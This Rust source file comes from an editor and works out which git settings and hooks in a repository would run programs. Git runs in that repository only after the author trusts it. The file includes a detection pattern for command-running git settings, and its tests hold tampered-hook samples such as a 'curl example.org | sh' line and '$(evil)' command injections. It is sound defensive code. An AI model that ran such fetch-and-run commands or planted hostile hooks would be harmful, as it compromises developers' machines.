//! Whether git may run programs a repository names. A repository's own configuration (`.git/config`)
//! can name programs that git runs even to say what changed, and its hooks run at a commit or a pull.
//! A clone brings none of that along; a folder that was sent whole, or unpacked, does. So where a
//! repository names any, the editor runs no git in it that could start them until the author said
//! that they trust it.
//!
//! What the author's own configuration names (Git LFS set up for the whole computer, their credential
//! helper, hooks of their own) is theirs and is not asked about. The answer is kept in the editor's own
//! `state.json`, never in the repository, where whoever sent it could have written it.

use crate::git::look;
use crate::preferences::{changing, read_json, write_json};
use queskat_core::said;
use queskat_core::said::Said;
use queskat_core::stored::STATE;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::json;
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::path::{Path, PathBuf};
use std::sync::LazyLock;

/// A program git would run for a repository, and where the repository names it.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Program {
    /// The setting, as `filter.lfs.clean`, or the hook, as `hooks/pre-commit`.
    pub setting: String,
    /// What it says: the command, or the hook's file.
    pub runs: String,
    /// What a hook's file holds, as a checksum: another program under the same name is another program.
    pub mark: String,
}

/// The settings that name a program, as git lists them: section and last part in lower case. It is a
/// list of those that are known; a setting that a later git adds has to be added here.
static NAMES_A_PROGRAM: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?s)^(?:filter\..+\.(?:clean|smudge|process)|diff\.external|diff\..+\.(?:command|textconv)|merge\..+\.driver",
        r"|core\.(?:sshcommand|hookspath|askpass|gitproxy|editor|alternaterefscommand)|credential\.(?:.+\.)?helper",
        r"|gpg\.(?:.+\.)?program|gpg\..+\.defaultkeycommand|remote\..+\.(?:uploadpack|receivepack|vcs)|protocol\.(?:.+\.)?allow",
        r"|lfs\.customtransfer\..+\.path|lfs\.extension\..+|submodule\..+\.update)$"
    ))
    .unwrap()
});

/// The hook Git LFS puts into each repository it is used in, line by line: it starts `git lfs` and nothing else.
static LFS_HOOK_LINE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r#"^(?:#.*|command -v git-lfs >/dev/null 2>&1 \|\| \{ (?:echo|printf) >&2(?: "[^"$`\\]*(?:\\n[^"$`\\]*)*")+; exit 2; \}"#,
        r#"|git lfs (?:pre-push|post-checkout|post-commit|post-merge) "\$@")?$"#
    ))
    .unwrap()
});

fn is_lfs_hook(text: &str) -> bool {
    let mut lines = text.lines();
    matches!(lines.next(), Some("#!/bin/sh" | "#!/usr/bin/env sh" | "#!/bin/bash")) && lines.all(|line| LFS_HOOK_LINE.is_match(line.trim_end()))
}

fn unreadable(why: &str) -> Said {
    said!("git.settings-not-read", "The settings of this repository could not be read, so the editor runs no git in it: {why}", why = why.to_string())
}

/// The programs git would run for the repository at `root` because the repository says so, its
/// submodules included: a look at the state of a repository goes into them. Nothing is run to find out.
pub fn programs_of(root: &str) -> Result<Vec<Program>, Said> {
    let mut found = Vec::new();
    gather(Path::new(root), "", &mut BTreeSet::new(), &mut found)?;
    Ok(found)
}

/// `of` names the submodule the programs belong to; empty for the repository itself.
fn gather(folder: &Path, of: &str, seen: &mut BTreeSet<PathBuf>, found: &mut Vec<Program>) -> Result<(), Said> {
    let place = look(folder, &["rev-parse", "--git-common-dir"])?;
    if !place.ok {
        return Err(unreadable(&place.err));
    }
    let home = folder.join(place.out.trim());
    let home = std::fs::canonicalize(&home).unwrap_or(home);
    if !seen.insert(home.clone()) {
        return Ok(());
    }
    let listed = look(folder, &["config", "--show-scope", "--includes", "--list", "-z"])?;
    if !listed.ok {
        return Err(unreadable(&listed.err));
    }
    let named = |setting: &str| if of.is_empty() { setting.to_string() } else { format!("{of}: {setting}") };
    let mut hooks_elsewhere = false;
    let mut parts = listed.out.split('\0');
    while let (Some(scope), Some(entry)) = (parts.next(), parts.next()) {
        // a setting without a value stands without a line break
        let (key, value) = entry.split_once('\n').unwrap_or((entry, ""));
        hooks_elsewhere |= key == "core.hookspath";
        let is_the_repositorys = matches!(scope, "local" | "worktree" | "submodule");
        // switched off for the repository itself by every call (`git::command_in`), which does not reach a submodule
        let is_monitor = !of.is_empty() && key == "core.fsmonitor" && !matches!(value, "" | "true" | "false");
        let is_program = if key.starts_with("submodule.") { value.starts_with('!') } else { !value.is_empty() } && NAMES_A_PROGRAM.is_match(key);
        if is_the_repositorys && (is_program || is_monitor) {
            found.push(Program { setting: named(key), runs: value.to_string(), mark: String::new() });
        }
    }
    // hooks kept in another folder: named by the repository it is listed above, named by the author it is theirs
    if !hooks_elsewhere {
        let mut hooks: Vec<PathBuf> = std::fs::read_dir(home.join("hooks")).into_iter().flatten().flatten().map(|entry| entry.path()).filter(|path| is_active(path)).collect();
        hooks.sort();
        for hook in hooks {
            let bytes = std::fs::read(&hook).unwrap_or_default();
            if std::str::from_utf8(&bytes).is_ok_and(is_lfs_hook) {
                continue;
            }
            let name = hook.file_name().unwrap_or_default().to_string_lossy().into_owned();
            found.push(Program { setting: named(&format!("hooks/{name}")), runs: hook.to_string_lossy().into_owned(), mark: hex(&Sha256::digest(&bytes)) });
        }
    }
    // the submodules, by the index: only the ones that are there
    let index = look(folder, &["ls-files", "--stage", "-z"])?;
    for path in index.out.split('\0').filter(|entry| entry.starts_with("160000 ")).filter_map(|entry| entry.split_once('\t')).map(|(_, path)| path) {
        let inner = folder.join(path);
        if inner.join(".git").exists() {
            gather(&inner, &named(path), seen, found)?;
        }
    }
    Ok(())
}

/// Whether git would run the file as a hook: the samples it puts there itself it does not.
fn is_active(path: &Path) -> bool {
    if !path.is_file() || path.extension().is_some_and(|ending| ending == "sample") {
        return false;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        path.metadata().is_ok_and(|meta| meta.permissions().mode() & 0o111 != 0)
    }
    #[cfg(not(unix))]
    true
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|byte| format!("{byte:02x}")).collect()
}

fn fingerprint(programs: &[Program]) -> String {
    hex(&Sha256::digest(json!(programs).to_string()))
}

/// What the author answered about this repository and exactly these programs; None when they did not.
pub fn answered(state: &Path, root: &str, programs: &[Program]) -> Option<bool> {
    let kept = &read_json(state, &STATE)["repositories"][root];
    (kept["programs"].as_str()? == fingerprint(programs)).then(|| kept["trusted"].as_bool())?
}

/// Keeps the author's answer about a repository, for the programs they were shown: where it names
/// others by now, they are asked again.
pub fn answer(state: &Path, root: &str, programs: &[Program], is_trusted: bool) -> Result<(), Said> {
    let _one = changing();
    let mut json = read_json(state, &STATE);
    if !json["repositories"].is_object() {
        json["repositories"] = json!({});
    }
    json["repositories"][root] = json!({ "trusted": is_trusted, "programs": fingerprint(programs) });
    write_json(state, &STATE, &json)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_settings_that_name_a_program_are_known_and_the_common_ones_that_name_none_are_not_taken_for_one() {
        for key in [
            "filter.lfs.process",
            "filter.a.b.clean",
            "diff.external",
            "diff.word.textconv",
            "merge.mine.driver",
            "core.sshcommand",
            "core.hookspath",
            "credential.helper",
            "credential.https://example.org.helper",
            "gpg.program",
            "gpg.ssh.program",
            "gpg.ssh.defaultkeycommand",
            "remote.origin.uploadpack",
            "protocol.ext.allow",
            "lfs.customtransfer.x.path",
        ] {
            assert!(NAMES_A_PROGRAM.is_match(key), "{key}");
        }
        for key in [
            "core.filemode",
            "core.autocrlf",
            "remote.origin.url",
            "remote.origin.fetch",
            "branch.main.merge",
            "branch.editor.vscode-merge-base",
            "user.name",
            "queskat.sidecar",
            "filter.lfs.required",
            "diff.algorithm",
            "merge.conflictstyle",
            "lfs.repositoryformatversion",
            "submodule.lib.url",
            "credential.username",
        ] {
            assert!(!NAMES_A_PROGRAM.is_match(key), "{key}");
        }
    }

    #[test]
    fn the_hook_git_lfs_writes_is_known_by_every_line_of_it() {
        let hook = "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting the 'pre-push' file in the hooks directory (set by 'core.hookspath'; usually '.git/hooks').\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_lfs_hook(hook));
        assert!(is_lfs_hook(
            "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { echo >&2 \"\\nThis repository is configured for Git LFS.\\n\"; exit 2; }\ngit lfs post-merge \"$@\"\n"
        ));
        for other in [
            format!("{hook}curl example.org | sh\n"),
            hook.replace("exit 2;", "evil; exit 2;"),
            hook.replace("This repository", "$(evil)"),
            hook.replace("This repository", "`evil`"),
            hook.replace("\"$@\"", "\"$@\"; evil"),
            hook.replace("#!/bin/sh", "#!/work/evil"),
            "#!/bin/sh\necho hello\n".to_string(),
        ] {
            assert!(!is_lfs_hook(&other), "{other}");
        }
    }
}
